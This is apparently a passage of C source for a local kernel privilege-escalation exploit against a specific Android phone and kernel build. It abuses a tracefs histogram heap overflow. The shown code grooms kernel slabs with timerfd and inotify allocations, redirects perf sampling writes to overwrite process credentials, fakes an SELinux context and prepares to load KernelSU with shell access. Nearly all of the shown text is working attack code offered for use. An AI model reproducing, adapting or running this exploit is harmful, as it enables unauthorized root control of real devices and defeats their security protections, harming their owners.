#define _GNU_SOURCE
// expr_opt.c — optimized tracefs histogram expr_str() heap-overflow chain
// Target: HONOR Magic7 Pro, Android 17, kernel 6.6.139-g160d27909d27 (arm64, 4K pages)
//
// Design (v1):
//   - 6.6.139 call-site constants (low 21 bits) + runtime trace event ids from tracefs
//   - batched timerfd burn / inotify fill (one drain per batch)
//   - layout pre-check BEFORE the overflowing T2 write (abort safely if slots not as expected)
//   - per-round heap grooming reduced 3 -> 2:
//       round1 = 136B PERF_SAMPLE_REGS_USER buffer -> cred write
//       round2 = 24B  buffer -> node A flip; V retargeted via synthetic_events rewrite
//                (last_cmd kfree+kstrdup LIFO reuse) -> node B flip with 1 fault
//   - perf ring head tracking: burn samples on page-0 (safe) to reach page-2 offset,
//     then 1 sample per target; DISABLE right after each fault batch (no munmap detach)
//   - fault pages pre-mapped upfront (no mmap syscalls in the critical path)
//   - idle CPU selection, signals blocked during sampling, in-memory log + phase timing
#include <ctype.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/inotify.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/timerfd.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#define TR "/sys/kernel/tracing"
#define MAXK 8192
#define CAPS 0x1FFFFFFFFFFULL
#define FFAULT_PAGES 1024

/* 6.6.139-g160 call_site & 0x1fffff */
#define CS_CRED      0x03ba7cULL
#define CS_INOTIFY   0x1d50e8ULL
#define CS_TIMERFD   0x09bba8ULL
#define CS_AVC_NEW   0x0b6c90ULL
#define CS_AVC_UPD   0x0b72c0ULL
#define CS_RBALLOC   0x01c69cULL

/* static call_site of prepare_creds' kmem_cache_alloc (vmlinux, slide=0) */
#define PREPARE_CREDS_CS_STATIC 0xffffffc08023ba7cULL

struct krec { uint32_t ev; int32_t pid; uint64_t cs, ptr, req, alloc; };
static struct krec g_k[MAXK];
static int g_kn;
static int g_seen_recs, g_seen_ev, g_read_bytes;
static int g_fill_debug;
static int g_debug_read;
static int g_tid, g_cpu;
static uint32_t g_ev_kmalloc = 270, g_ev_kcache = 269;

static int trigger_fd = -1, synth_fd = -1, tracing_fd = -1, raw_fd = -1, xko_fd = -1;
static uint64_t g_slide;
static char g_ksu_params[384] = "allow_shell=1";
static const char *g_ksud_path;
static const char *g_bundle_dir;
static const char *g_out_dir;
static char g_ksud_buf[512];
static char g_ko_path[512];
static pid_t g_kopatch_pid = -1;
static const char *g_mgr_pkg = "com.sukisu.nova";
static const char *g_mgr_comp = "com.sukisu.nova/.ui.mskzfsgecnvActivityAliasDefault";
static int g_mgr_uid;
static int g_fastpatched;
static int g_no_launch;
static int g_avc_thresh_raised;
static char g_kopatch_ko_in[512];
static char g_kopatch_syms[512];
static char g_kopatch_rel[128];
static char g_kopatch_slide[32];
static int g_fake_sid;
static int g_enfroute;
static int g_kprobe;
static int g_inittrace, g_it_km_val = -1, g_it_kc_val = -1;
static const char *g_enftest_ko;
static int g_perf0 = -1, g_perf1 = -1;
static pid_t g_cleaner_pid = -1;
static int g_cleaner_wfd = -1;
struct cleaner_shared {
	volatile size_t loglen;
	int nt1;
	int nt2;
	int tr_on_saved;
	int quiesced;
	char log[65536];
	char t1[8][320];
	char t2var[8][16];
};
static struct cleaner_shared *g_cs;
static uint8_t *g_enftest_img; /* preloaded ko image (read before cred write) */
static size_t g_enftest_len;
static int g_tr_on_saved = -1;
static char g_clean_t1[8][320];
static int g_nt1;
static char g_clean_t2var[8][16];
static int g_nt2;
static void add_clean_t1(const char *str)
{
	if (g_nt1 < 8) {
		strncpy(g_clean_t1[g_nt1], str, 319);
		g_clean_t1[g_nt1][319] = 0;
		g_nt1++;
	}
}
static void add_clean_t2(const char *var)
{
	if (g_nt2 < 8) {
		strncpy(g_clean_t2var[g_nt2], var, 15);
		g_clean_t2var[g_nt2][15] = 0;
		g_nt2++;
	}
}

/* ---- in-memory log ---- */
static char g_log[65536];
static size_t g_loglen;
static void logf(const char *fmt, ...)
{
	va_list ap;
	int n;
	if (g_loglen >= sizeof(g_log) - 256)
		return;
	va_start(ap, fmt);
	n = vsnprintf(g_log + g_loglen, sizeof(g_log) - g_loglen, fmt, ap);
	va_end(ap);
	if (n > 0) {
		size_t nn = (size_t)n;
		if (nn >= sizeof(g_log) - g_loglen)
			nn = sizeof(g_log) - g_loglen - 1;
		g_loglen += nn;
	}
}
static void log_flush(void)
{
	size_t off = 0;
	while (off < g_loglen) {
		ssize_t w = write(1, g_log + off, g_loglen - off);
		if (w <= 0)
			break;
		off += (size_t)w;
	}
}

/* ---- phase timing ---- */
struct mark { const char *name; uint64_t ns; };
static struct mark g_marks[64];
static int g_nmarks;
static uint64_t now_ns(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}
static void mark(const char *name)
{
	if (g_nmarks < 64) {
		g_marks[g_nmarks].name = name;
		g_marks[g_nmarks].ns = now_ns();
		g_nmarks++;
	}
}
static void dump_marks(void)
{
	uint64_t prev = g_nmarks ? g_marks[0].ns : 0;
	for (int i = 0; i < g_nmarks; i++) {
		logf("  [t] %-18s +%8.3f ms  (total %8.3f ms)\n",
		     g_marks[i].name,
		     i ? (double)(g_marks[i].ns - prev) / 1e6 : 0.0,
		     (double)(g_marks[i].ns - g_marks[0].ns) / 1e6);
		prev = g_marks[i].ns;
	}
}

static uint32_t rd32(const uint8_t *p) { uint32_t v; memcpy(&v, p, 4); return v; }
static uint64_t rd64(const uint8_t *p) { uint64_t v; memcpy(&v, p, 8); return v; }
static int16_t rd16(const uint8_t *p) { uint16_t v; memcpy(&v, p, 2); return (int16_t)v; }

static int read_file(const char *path, char *b, size_t n)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	ssize_t r;
	if (fd < 0) { b[0] = 0; return -1; }
	r = read(fd, b, n - 1);
	close(fd);
	if (r < 0) r = 0;
	b[r] = 0;
	return (int)r;
}

static int read_int_file(const char *path, int dflt)
{
	char b[64];
	if (read_file(path, b, sizeof b) <= 0)
		return dflt;
	return atoi(b) ? atoi(b) : dflt;
}

static void parse_page(const uint8_t *page, size_t len)
{
	if (len < 16)
		return;
	uint64_t commit = rd64(page + 8);
	if (commit > len - 16)
		commit = len - 16;
	const uint8_t *data = page + 16;
	size_t off = 0;
	while (off + 4 <= commit) {
		uint32_t hdr = rd32(data + off);
		uint32_t type_len = hdr & 0x1F;
		const uint8_t *rec;
		size_t rlen, total;
		if (type_len == 0) {
			if (off + 8 > commit) break;
			total = 4 + (size_t)rd32(data + off + 4);
			if (total < 8 || off + total > commit) break;
			rec = data + off + 8; rlen = total - 8; off += total;
		} else if (type_len == 29) {
			if ((hdr >> 5) == 0 || off + 8 > commit) break;
			total = 4 + (size_t)rd32(data + off + 4);
			if (total < 4 || off + total > commit) break;
			off += total; continue;
		} else if (type_len == 30 || type_len == 31) {
			off += 8; continue;
		} else {
			total = (size_t)type_len * 4 + 4;
			if (off + total > commit) break;
			rec = data + off + 4; rlen = total - 4; off += total;
		}
		if (rlen >= 40) {
			uint32_t typ = (uint32_t)(uint16_t)rd16(rec);
			g_seen_recs++;
			if (typ == g_ev_kmalloc || typ == g_ev_kcache) {
				g_seen_ev++;
				int32_t pid = (int32_t)rd32(rec + 4);
				if (pid == g_tid && g_kn < MAXK) {
					g_k[g_kn].ev = typ;
					g_k[g_kn].pid = pid;
					g_k[g_kn].cs = rd64(rec + 8);
					g_k[g_kn].ptr = rd64(rec + 16);
					g_k[g_kn].req = rd64(rec + 24);
					g_k[g_kn].alloc = rd64(rec + 32);
					if (g_fill_debug && g_kn < 4)
						logf("    rec ev=%u cs=%#llx ptr=%#llx req=%llu alloc=%llu\n",
						     typ, (unsigned long long)g_k[g_kn].cs,
						     (unsigned long long)g_k[g_kn].ptr,
						     (unsigned long long)g_k[g_kn].req,
						     (unsigned long long)g_k[g_kn].alloc);
					g_kn++;
				}
			}
		}
	}
}

static int drain(void)
{
	uint8_t page[8192];
	g_kn = 0;
	g_seen_recs = 0;
	g_seen_ev = 0;
	g_read_bytes = 0;
	for (;;) {
		errno = 0;
		ssize_t r = read(raw_fd, page, sizeof page);
		if (r <= 0) {
			if (g_debug_read)
				logf("  read(raw_fd) -> %zd errno=%d\n", r, errno);
			break;
		}
		g_read_bytes += (int)r;
		parse_page(page, (size_t)r);
	}
	return g_kn;
}


/* ---- synth payload / constraints ---- */
static void build_payload(uint8_t payload[255], uint64_t v)
{
	memcpy(payload, &v, 8);
	memset(payload + 8, 'A', 182);
	payload[190] = ';';
	memset(payload + 191, 'A', 64);
}
/* v2_ok: same constraints as the original PoC */
static int v2_ok(uint64_t v)
{
	uint8_t b[8];
	int ws = 0;
	memcpy(b, &v, 8);
	for (int i = 0; i < 8; i++) {
		if (b[i] == 0x00 || b[i] == 0x0a || b[i] == 0x23)
			return 0;
		if (b[i] == 0x09 || b[i] == 0x0b || b[i] == 0x0c ||
		    b[i] == 0x0d || b[i] == 0x20) {
			if (i == 0)
				return 0;
			ws++;
		}
	}
	if (b[0] == 0x21)
		return 0;
	if (ws > 1)
		return 0;
	return 1;
}

/* ---- heap triple state ---- */
struct slabinfo { uint64_t base; int fd[32]; uint64_t addr[32]; };
static struct slabinfo g_slabs[512];
static int g_nslabs;
static int g_S = -1, g_i = -1;
static int g_triple_fd[3];
static uint64_t g_triple_addr[3];
static int g_inofds[1024];
static int g_ninofds;

static struct slabinfo *slab_get(uint64_t base)
{
	for (int i = 0; i < g_nslabs; i++)
		if (g_slabs[i].base == base)
			return &g_slabs[i];
	if (g_nslabs >= 512)
		return NULL;
	struct slabinfo *s = &g_slabs[g_nslabs++];
	memset(s, 0, sizeof *s);
	s->base = base;
	for (int i = 0; i < 32; i++)
		s->fd[i] = -1;
	return s;
}


static int find_triple(struct slabinfo *s, int *pi)
{
	for (int i = 1; i <= 30; i++)
		if (s->fd[i - 1] >= 0 && s->fd[i] >= 0 && s->fd[i + 1] >= 0) {
			*pi = i;
			return 1;
		}
	return 0;
}

static void close_round_fds(void)
{
	int n = 0;
	for (int i = 0; i < g_ninofds; i++) {
		if (g_inofds[i] >= 0 && close(g_inofds[i]) == 0)
			n++;
		g_inofds[i] = -1;
	}
	logf("  closed %d/%d inotify fds\n", n, g_ninofds);
	g_ninofds = 0;
}

static void ingest_inotify_batch(int *fds, int nfds)
{
	int k = 0;
	for (int i = 0; i < g_kn && k < nfds; i++) {
		struct krec *r = &g_k[i];
		if (r->ev == g_ev_kmalloc && r->alloc == 256 && r->req == 216 &&
		    (r->cs & 0x1FFFFFULL) == CS_INOTIFY) {
			int fd = fds[k++];
			uint64_t base = r->ptr & ~0x1FFFULL;
			int idx = (int)((r->ptr & 0x1FFFULL) >> 8);
			struct slabinfo *s = slab_get(base);
			if (s) {
				s->fd[idx] = fd;
				s->addr[idx] = r->ptr;
			}
		}
	}
}


/* last matching inotify record in current drain */
static uint64_t last_inotify_ptr(void)
{
	uint64_t p = 0;
	for (int i = 0; i < g_kn; i++) {
		struct krec *r = &g_k[i];
		if (r->ev == g_ev_kmalloc && r->alloc == 256 && r->req == 216 &&
		    (r->cs & 0x1FFFFFULL) == CS_INOTIFY)
			p = r->ptr;
	}
	return p;
}

static void burn_timerfds(void)
{
	uint64_t cur_slab = 0;
	int run = 0, burn = 0;
	const int B = 8;
	/*
	 * kmalloc-256 typically has hundreds of node-partial slabs with only a
	 * few free objects each (~3/32).  Consume them until a slab holding at
	 * least 16 of our timerfds fills up and the allocator moves to the
	 * next base: that means we reached (or nearly reached) a fresh slab,
	 * which inotify can then fill densely enough to form a consecutive
	 * triple with a free slot for the verification probe.  (Requiring all
	 * 32 slots to be ours fails when another CPU0 task steals slots.)
	 */
	while (burn < 8000) {
		for (int i = 0; i < B; i++) {
			int fd = timerfd_create(CLOCK_MONOTONIC, TFD_CLOEXEC | TFD_NONBLOCK);
			if (fd < 0) {
				logf("  burner timerfd err %s after %d\n", strerror(errno), burn);
				goto done;
			}
		}
		drain();
		for (int i = 0; i < g_kn; i++) {
			struct krec *r = &g_k[i];
			if (r->ev == g_ev_kmalloc && r->alloc == 256 && r->req == 224 &&
			    (r->cs & 0x1FFFFFULL) == CS_TIMERFD) {
				uint64_t base = r->ptr & ~0x1FFFULL;
				if (base == cur_slab)
					run++;
				else {
					cur_slab = base;
					run = 1;
				}
				burn++;
				if (run >= 32)
					goto done;
			}
		}
	}
done:
	logf("  burner: burn=%d slab=%#llx run=%d\n", burn,
	     (unsigned long long)cur_slab, run);
}

static int fill_and_probe(void)
{
	burn_timerfds();

	const int INB = 8;
	for (int attempt = 0; attempt < 4; attempt++) {
		g_nslabs = 0;
		g_S = -1;
		g_i = -1;
		g_ninofds = 0;
		int total = 0;
		int quota_hit = 0;
		int found = 0;
		while (total < 256 && !found) {
			int batch[INB];
			int nb = 0;
			for (int k = 0; k < INB; k++) {
				int fd = inotify_init1(0);
				if (fd < 0) {
					logf("  inotify_init1 err %s (total=%d attempt=%d)\n",
					     strerror(errno), total, attempt);
					quota_hit = 1;
					break;
				}
				batch[nb++] = fd;
				if (g_ninofds < 1024)
					g_inofds[g_ninofds++] = fd;
				else
					close(fd);
			}
			if (nb == 0)
				break;
			drain();
			uint64_t last_base = 0;
			int nmatch = 0;
			for (int i = 0; i < g_kn; i++) {
				struct krec *r = &g_k[i];
				if (r->ev == g_ev_kmalloc && r->alloc == 256 &&
				    r->req == 216 && (r->cs & 0x1FFFFFULL) == CS_INOTIFY) {
					nmatch++;
					last_base = r->ptr & ~0x1FFFULL;
				}
			}
			if (g_fill_debug)
				logf("    fill: total=%d nb=%d kn=%d match=%d nslabs=%d last=%#llx\n",
				     total, nb, g_kn, nmatch, g_nslabs,
				     (unsigned long long)last_base);
			ingest_inotify_batch(batch, nb);
			total += nb;

			/* Only the slab that is still the per-cpu active slab
			 * can be grown by probe P; older full slabs always miss. */
			if (!last_base)
				continue;
			int si = -1;
			for (int k = 0; k < g_nslabs; k++)
				if (g_slabs[k].base == last_base) { si = k; break; }
			if (si < 0)
				continue;
			struct slabinfo *sl = &g_slabs[si];
			int used = 0;
			for (int k = 0; k < 32; k++)
				if (sl->fd[k] >= 0)
					used++;
			int i;
			if (!find_triple(sl, &i))
				continue;
			/* probe P must land in the same slab */
			int P = inotify_init1(0);
			if (P < 0) {
				logf("  probe inotify err %s\n", strerror(errno));
				quota_hit = 1;
				break;
			}
			drain();
			uint64_t pp = last_inotify_ptr();
			uint64_t pbase = pp & ~0x1FFFULL;
			if (g_fill_debug)
				logf("    probe: slab=%#llx i=%d P=%#llx %s\n",
				     (unsigned long long)sl->base, i,
				     (unsigned long long)pp,
				     (pbase == sl->base) ? "HIT" : "miss");
			if (pp && pbase == sl->base) {
				close(P);
				g_S = si;
				g_i = i;
				g_triple_fd[0] = sl->fd[i - 1];
				g_triple_fd[1] = sl->fd[i];
				g_triple_fd[2] = sl->fd[i + 1];
				g_triple_addr[0] = sl->addr[i - 1];
				g_triple_addr[1] = sl->addr[i];
				g_triple_addr[2] = sl->addr[i + 1];
				/* drop every inotify instance except the triple */
				for (int k = 0; k < 32; k++) {
					int fd = sl->fd[k];
					if (fd >= 0 && fd != g_triple_fd[0] &&
					    fd != g_triple_fd[1] &&
					    fd != g_triple_fd[2]) {
						close(fd);
						sl->fd[k] = -1;
					}
				}
				g_inofds[0] = g_triple_fd[0];
				g_inofds[1] = g_triple_fd[1];
				g_inofds[2] = g_triple_fd[2];
				g_ninofds = 3;
				logf("  fill: total=%d slab=%#llx i=%d used=%d slots=(%#llx,%#llx,%#llx)\n",
				     total, (unsigned long long)sl->base, i, used,
				     (unsigned long long)g_triple_addr[0],
				     (unsigned long long)g_triple_addr[1],
				     (unsigned long long)g_triple_addr[2]);
				found = 1;
				break;
			}
			close(P);
		}
		if (found)
			return 0;
		/* release quota and retry (e.g. uid2000 bucket pressured) */
		close_round_fds();
		if (!quota_hit && total >= 256)
			logf("  fill: attempt %d exhausted %d fds\n", attempt, total);
		usleep(2000);
	}
	logf("  fill_and_probe: no triple/probe after retries\n");
	return -1;
}

/* ---- fault sampling ---- */
struct fault_args { uint64_t r[15]; uint64_t base; uint64_t cnt; };
static struct fault_args g_fa;
static void *g_farea;
static int g_fault_pages;

__asm__(
".text\n"
".type fault_loop_asm, %function\n"
"fault_loop_asm:\n"
"  stp x19, x30, [sp, #-16]!\n"
"  mov x19, x0\n"
"  ldr x0, [x19, #0]\n"
"  ldr x1, [x19, #8]\n"
"  ldr x2, [x19, #16]\n"
"  ldr x3, [x19, #24]\n"
"  ldr x4, [x19, #32]\n"
"  ldr x5, [x19, #40]\n"
"  ldr x6, [x19, #48]\n"
"  ldr x7, [x19, #56]\n"
"  ldr x8, [x19, #64]\n"
"  ldr x9, [x19, #72]\n"
"  ldr x10, [x19, #80]\n"
"  ldr x11, [x19, #88]\n"
"  ldr x12, [x19, #96]\n"
"  ldr x13, [x19, #104]\n"
"  ldr x14, [x19, #112]\n"
"  ldr x15, [x19, #120]\n"
"  ldr x16, [x19, #128]\n"
"  mov x17, #4096\n"
"1:\n"
"  cbz x16, 2f\n"
"  str xzr, [x15]\n"
"  add x15, x15, x17\n"
"  subs x16, x16, #1\n"
"  b.ne 1b\n"
"2:\n"
"  ldp x19, x30, [sp], #16\n"
"  ret\n"
".size fault_loop_asm, .-fault_loop_asm\n"
);
extern void fault_loop_asm(struct fault_args *fa);

typedef struct writer {
	int fd;
	int size;
	uint64_t head;
	uint64_t slot2;      /* adjacent last_cmd slot (i+1) */
	void *map;           /* perf mmap metadata page (data_head at +0x400) */
} writer_t;

/* Perf mmap page data_head: the kernel's authoritative ring-buffer head. */
static uint64_t perf_kernel_head(const void *map)
{
	if (!map || map == (void *)-1)
		return 0;
	return *(volatile uint64_t *)((const char *)map + 0x400);
}

/* returns 0 = sampled+disabled; 1 = sampled but DISABLE denied (event torn
 * down via close + munmap); -1 = failed before the sample */
static int sample_batch(int perf_fd, int n, const uint64_t regs[15], void *map)
{
	if (n <= 0)
		return 0;
	if (g_fault_pages + n > FFAULT_PAGES) {
		logf("  fault pages exhausted\n");
		return -1;
	}
	memset(&g_fa, 0, sizeof g_fa);
	memcpy(g_fa.r, regs, 15 * sizeof(uint64_t));
	g_fa.base = (uint64_t)((uint8_t *)g_farea + (size_t)g_fault_pages * 4096UL);
	g_fa.cnt = (uint64_t)n;
	errno = 0;
	if (ioctl(perf_fd, PERF_EVENT_IOC_ENABLE, 0) != 0) {
		logf("  ENABLE fail errno=%d\n", errno);
		return -1;
	}
	fault_loop_asm(&g_fa);
	errno = 0;
	if (ioctl(perf_fd, PERF_EVENT_IOC_DISABLE, 0) != 0) {
		int de = errno;
		/* The sample has already been delivered (the fault happened while
		 * enabled).  perf_ioctl() runs security_perf_event_write(), which
		 * uses current_sid(): after a fake-SID cred write SELinux denies
		 * it and the event stays enabled.  close(fd) alone does NOT
		 * destroy it: the ring-buffer mmap holds its own file reference
		 * until munmap().  Any later user-mode page fault would append
		 * another 136-byte sample at the next ring offset (for the cred
		 * write that is cred+0x88) and clobber cred->user_ns / ucounts /
		 * group_info with fault-time registers (seen as group_info=1 ->
		 * in_group_p fault in /proc/self/attr/current).  Drop both refs. */
		close(perf_fd);
		if (map)
			munmap(map, 8192);
		logf("  DISABLE fail errno=%d -> closed fd + unmapped rb\n", de);
		g_fault_pages += n;
		return 1;
	}
	g_fault_pages += n;
	return 0;
}

/* Retarget V with arbitrary 8 bytes: free last_cmd (slot2) into a small
 * allocation, then setxattr()'s vmemdup_user(size=200) takes the 256-byte
 * slot and copies raw bytes at offset 0 (unlike synth commands, no newline/
 * '#'/NUL restrictions).  The buffer is freed at syscall end; data stays. */
static uint8_t g_rawbuf[200];
static int retarget_raw(writer_t *w, uint64_t v)
{
	memcpy(g_rawbuf, &v, 8);
	memset(g_rawbuf + 8, 'B', sizeof g_rawbuf - 8);
	for (int tries = 0; tries < 3; tries++) {
		drain();
		write(synth_fd, "x", 1); /* kfree(last_cmd) -> slot2 free */
		drain();
		syscall(SYS_setxattr, "/data/local/tmp/.x_noexist",
			"user.x", g_rawbuf, sizeof g_rawbuf, 0);
		drain();
		int ok = 0;
		for (int i = 0; i < g_kn; i++) {
			struct krec *r = &g_k[i];
			if (r->ev == g_ev_kmalloc && r->alloc == 256 &&
			    r->req == sizeof g_rawbuf) {
				if (r->ptr == w->slot2)
					ok = 1;
			}
		}
		if (ok)
			return 0;
	}
	logf("  retarget_raw FAIL v=%#llx (slot2=%#llx)\n",
	     (unsigned long long)v, (unsigned long long)w->slot2);
	return -1;
}


/* burn page-0 samples until the next sample start is on a page-2 window */
static int advance_to_page2(writer_t *w, const uint64_t zero_regs[15])
{
	for (int guard = 0; guard < 16; guard++) {
		uint64_t kh = perf_kernel_head(w->map);
		if (w->map && kh != w->head) {
			logf("  advance head sync: model=%llu kernel=%llu\n",
			     (unsigned long long)w->head, (unsigned long long)kh);
			w->head = kh;
		}
		if (((w->head >> 12) & 50ULL) == 2)
			return 0;
		if (((w->head >> 12) & 50ULL) != 0) {
			logf("  danger page idx=%llu head=%llu\n",
			     (unsigned long long)((w->head >> 12) & 50ULL),
			     (unsigned long long)w->head);
			return -1;
		}
		/* find smallest n>=1 s.t. head + n*size is in an idx-2 page */
		uint64_t h = w->head;
		uint64_t n = 0;
		int ok = 0;
		while (n < 4096) {
			h += (uint64_t)w->size;
			n++;
			uint64_t idx = (h >> 12) & 50ULL;
			if (idx == 0)
				continue;
			if (idx != 2) {
				logf("  danger during advance idx=%llu\n", (unsigned long long)idx);
				return -1;
			}
			ok = 1;
			break;
		}
		if (!ok)
			return -1;
		/* verify every burned sample starts in an idx-0 page and no wrap surprise */
		uint64_t hs = w->head;
		for (uint64_t k = 0; k < n; k++) {
			uint64_t idx = ((hs + k * (uint64_t)w->size) >> 12) & 50ULL;
			if (idx != 0) {
				logf("  burn sample %llu in idx=%llu page\n",
				     (unsigned long long)k, (unsigned long long)idx);
				return -1;
			}
		}
		int sr = sample_batch(w->fd, (int)n, zero_regs, w->map);
		if (sr != 0) {
			if (sr > 0) {
				w->fd = -1;
				w->map = NULL;
			}
			return -1;
		}
		w->head += n * (uint64_t)w->size;
	}
	return -1;
}

/* write one target (24B or 136B depending on writer) using 1 sample */
static int write_one_target(writer_t *w, uint64_t target, const uint64_t regs[15],
			    int *out_off)
{
	uint64_t zero_regs[15];
	memset(zero_regs, 0, sizeof zero_regs);

	for (int outer = 0; outer < 512; outer++) {
		/* Trust the kernel's data_head over our model: any unexpected
		 * sample (extra fault, lost record) would otherwise make the
		 * 136-byte record land off target. */
		uint64_t kh = perf_kernel_head(w->map);
		if (w->map && kh != w->head) {
			logf("  target head sync: model=%llu kernel=%llu\n",
			     (unsigned long long)w->head, (unsigned long long)kh);
			w->head = kh;
		}
		uint64_t idx = (w->head >> 12) & 50ULL;
		if (idx == 0) {
			if (advance_to_page2(w, zero_regs) != 0)
				return -1;
			continue;
		}
		if (idx != 2) {
			logf("  target: danger page idx=%llu head=%llu\n",
			     (unsigned long long)idx, (unsigned long long)w->head);
			return -1;
		}
		uint64_t off = w->head & 0xFFFULL;
		if (off + (uint64_t)w->size > 4096ULL) {
			logf("  target: straddle off=%#llx size=%d head=%llu\n",
			     (unsigned long long)off, w->size,
			     (unsigned long long)w->head);
			return -1;
		}
		uint64_t v = target - off;
		if (retarget_raw(w, v) != 0)
			return -1;
		int sr = sample_batch(w->fd, 1, regs, w->map);
		if (sr < 0)
			return -1;
		if (sr > 0) {
			/* DISABLE denied; event torn down via close + munmap */
			w->fd = -1;
			w->map = NULL;
		}
		w->head += (uint64_t)w->size;
		if (w->map) {
			uint64_t kh2 = perf_kernel_head(w->map);
			if (kh2 != w->head)
				logf("  target post-sample head: model=%llu kernel=%llu\n",
				     (unsigned long long)w->head,
				     (unsigned long long)kh2);
		}
		if (out_off)
			*out_off = (int)off;
		return 0;
	}
	return -1;
}

/* ---- perf open ---- */
static int open_perf(uint64_t regs_mask)
{
	struct perf_event_attr attr;
	memset(&attr, 0, sizeof attr);
	attr.type = PERF_TYPE_SOFTWARE;
	attr.size = sizeof attr;
	attr.config = PERF_COUNT_SW_PAGE_FAULTS;
	attr.sample_period = 1;
	attr.sample_type = PERF_SAMPLE_REGS_USER;
	attr.sample_regs_user = regs_mask;
	attr.disabled = 1;
	attr.exclude_kernel = 1;
	attr.exclude_hv = 1;
	attr.watermark = 1;
	attr.wakeup_watermark = 0x7fffffff;
	errno = 0;
	int fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1, 0);
	if (fd >= 0)
		(void)fcntl(fd, F_SETFD, FD_CLOEXEC);
	logf("  perf_event_open(mask=%#llx) fd=%d errno=%d\n",
	     (unsigned long long)regs_mask, fd, errno);
	return fd;
}

/* ---- CPU pick ---- */
static int read_cpu_ticks(unsigned long long tot[64], unsigned long long idl[64])
{
	FILE *f = fopen("/proc/stat", "r");
	if (!f)
		return -1;
	char line[512];
	int nc = 0;
	while (fgets(line, sizeof line, f)) {
		int cpu;
		unsigned long long v[8] = {0};
		if (strncmp(line, "cpu", 3) != 0 || line[3] < '0' || line[3] > '9')
			continue;
		int n = sscanf(line, "cpu%d %llu %llu %llu %llu %llu %llu %llu %llu",
			       &cpu, &v[0], &v[1], &v[2], &v[3], &v[4], &v[5], &v[6], &v[7]);
		if (n < 5 || cpu < 0 || cpu >= 64)
			continue;
		unsigned long long total = 0;
		for (int i = 0; i < 8; i++)
			total += v[i];
		tot[cpu] = total;
		idl[cpu] = v[3] + (n > 5 ? v[4] : 0);
		if (cpu + 1 > nc)
			nc = cpu + 1;
	}
	fclose(f);
	return nc;
}

static int pick_cpu(void)
{
	const char *e = getenv("EXPR_CPU");
	if (e && *e)
		return atoi(e);
	unsigned long long t0[64] = {0}, i0[64] = {0};
	unsigned long long t1[64] = {0}, i1[64] = {0};
	int nc = read_cpu_ticks(t0, i0);
	if (nc <= 0)
		return 0;
	usleep(2000);
	int nc2 = read_cpu_ticks(t1, i1);
	if (nc2 < nc)
		nc = nc2;
	int best = -1;
	double best_ratio = 2.0;
	for (int c = 0; c < nc; c++) {
		unsigned long long dt = t1[c] - t0[c];
		unsigned long long di = i1[c] - i0[c];
		if (dt == 0)
			continue;
		double ratio = (double)(dt - (di > dt ? dt : di)) / (double)dt;
		if (ratio < best_ratio) {
			best_ratio = ratio;
			best = c;
		}
	}
	if (best < 0)
		return 0;
	cpu_set_t set;
	if (sched_getaffinity(0, sizeof set, &set) == 0 && !CPU_ISSET(best, &set)) {
		for (int i = 0; i < CPU_SETSIZE; i++)
			if (CPU_ISSET(i, &set))
				return i;
		return 0;
	}
	return best;
}

/* ---- diagnostic kprobe (only with --kprobe) ---- */
static void setup_kprobe(void)
{
	int fd = open(TR "/kprobe_events", O_WRONLY | O_APPEND | O_CLOEXEC);
	if (fd < 0) {
		logf("kprobe: open kprobe_events fail errno=%d\n", errno);
		return;
	}
	const char *p1 = "p:ccap cap_capable cred=%x0 ns=%x1 cap=%x2 eff=+0x40(%x0):x64 uns=+0x90(%x0):x64\n";
	const char *p2 = "r:ccapret cap_capable ret=$retval\n";
	errno = 0;
	ssize_t w1 = write(fd, p1, strlen(p1));
	int e1 = errno;
	errno = 0;
	ssize_t w2 = write(fd, p2, strlen(p2));
	int e2 = errno;
	close(fd);
	logf("kprobe: add p=%zd/%d r=%zd/%d\n", w1, e1, w2, e2);
	char fpath[192], buf[64];
	const char *evs[2] = { "ccap", "ccapret" };
	for (int i = 0; i < 2; i++) {
		snprintf(fpath, sizeof fpath, TR "/events/kprobes/%s/filter", evs[i]);
		int ff = open(fpath, O_WRONLY | O_CLOEXEC);
		if (ff >= 0) {
			snprintf(buf, sizeof buf, "common_pid == %d", g_tid);
			ssize_t wf = write(ff, buf, strlen(buf));
			logf("kprobe: filter %s=%zd errno=%d\n", evs[i], wf, errno);
			close(ff);
		}
	}
	snprintf(fpath, sizeof fpath, TR "/events/kprobes/enable");
	int ef = open(fpath, O_WRONLY | O_CLOEXEC);
	if (ef >= 0) {
		ssize_t we = write(ef, "1", 1);
		logf("kprobe: enable=%zd errno=%d\n", we, errno);
		close(ef);
	} else {
		logf("kprobe: enable open fail errno=%d\n", errno);
	}
}

/* ---- diagnostic: trace KSU init inner steps (--inittrace) ---- */
static const char *g_it_probes[] = {
	"p:it_pw policydb_write\n",
	"r:it_pw_ret policydb_write ret=$retval\n",
	"p:it_pr policydb_read\n",
	"r:it_pr_ret policydb_read ret=$retval\n",
	"p:it_pd policydb_destroy\n",
	"r:it_pd_ret policydb_destroy\n",
	"p:it_rcu synchronize_rcu\n",
	"r:it_rcu_ret synchronize_rcu\n",
	"p:it_avc avc_ss_reset\n",
	"r:it_avc_ret avc_ss_reset\n",
	"p:it_ctx security_secctx_to_secid\n",
	"r:it_ctx_ret security_secctx_to_secid\n",
};
static const char *g_it_names[] = {
	"it_pw", "it_pw_ret", "it_pr", "it_pr_ret", "it_pd", "it_pd_ret",
	"it_rcu", "it_rcu_ret", "it_avc", "it_avc_ret", "it_ctx", "it_ctx_ret",
};
static void init_trace_resume_kmem(void)
{
	char eb[16];
	if (g_it_km_val == 1) {
		if (read_file(TR "/events/kmem/kmalloc/enable", eb, sizeof eb) >= 0 && atoi(eb) == 0) {
			int e = open(TR "/events/kmem/kmalloc/enable", O_WRONLY | O_CLOEXEC);
			if (e >= 0) { write(e, "1", 1); close(e); }
		}
	}
	if (g_it_kc_val == 1) {
